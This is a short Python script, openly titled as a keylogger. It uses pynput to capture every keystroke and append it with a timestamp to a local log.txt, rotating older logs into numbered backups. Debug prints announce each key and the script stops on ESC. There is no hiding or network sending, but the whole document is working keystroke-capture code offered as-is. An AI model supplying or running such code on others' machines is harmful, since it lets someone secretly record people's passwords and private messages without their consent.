# Keylogger with Timestamp and File Backup

from pynput.keyboard import Key, Listener
from datetime import datetime
import os

# 🔥 DEBUG: Check if program starts
print("Program started successfully")

# 🔥 DEBUG: Show where file will be saved
print("File will be saved at:", os.getcwd())

# Step 1: Backup previous log file if it exists
if os.path.exists("log.txt"):
    i = 1
    while os.path.exists(f"log_{i}.txt"):
        i += 1
    os.rename("log.txt", f"log_{i}.txt")
    print(f"Old log backed up as log_{i}.txt")

# Step 2: Create new log file
try:
    with open("log.txt", "w") as f:
        f.write("=== Keylogger Started ===\n")
    print("log.txt created successfully")
except Exception as e:
    print("Error creating file:", e)

# Step 3: Store keys
keys = []

# Step 4: On key press
def on_press(key):
    keys.append(key)
    write_file(keys)

    try:
        print(f"Key pressed: {key.char}")
    except AttributeError:
        print(f"Special key pressed: {key}")

# Step 5: Write to file
def write_file(keys):
    try:
        with open("log.txt", "a") as f:
            for key in keys:
                k = str(key).replace("'", "")
                timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
                f.write(f"[{timestamp}] {k}\n")
        keys.clear()
    except Exception as e:
        print("Error writing file:", e)

# Step 6: Stop on ESC
def on_release(key):
    print(f"{key} released")

    if key == Key.esc:
        print("Program stopped")
        return False

# Step 7: Start listener
try:
    with Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()
except Exception as e:
    print("Listener error:", e)